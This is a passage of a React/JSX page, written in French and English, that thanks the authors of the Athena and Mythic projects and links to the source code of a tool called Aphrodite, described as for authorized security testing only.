          </>} en={<>Thanks to{" "} <a href="https://blog.checkymander.com/red%20team/c2/Athena/" target="_blank" rel="noopener noreferrer" className="text-primary underline underline-offset-4 hover:no-underline" > Scottie Austin for Athena </a>{" "} and to{" "} <a href="https://github.com/its-a-feature/Mythic" target="_blank" rel="noopener noreferrer" className="text-primary underline underline-offset-4 hover:no-underline" > its-a-feature for Mythic </a> . Without those two projects, Aphrodite wouldn&apos;t exist.</>} /></p>
          <p className="text-muted-foreground"><T fr={<>
            Le code source est disponible sur{" "}
            <a
              href="https://github.com/0xbbuddha/aphrodite"
              target="_blank"
              rel="noopener noreferrer"
              className="text-primary underline underline-offset-4 hover:no-underline"
            >
              github.com/0xbbuddha/aphrodite
            </a>
            . Pour authorized security testing uniquement.
          </>} en={<>The source code is available at{" "} <a href="https://github.com/0xbbuddha/aphrodite" target="_blank" rel="noopener noreferrer" className="text-primary underline underline-offset-4 hover:no-underline" > github.com/0xbbuddha/aphrodite </a> . For authorized security testing only.</>} /></p>
        </section>
      </article>
    </div>
  );
}
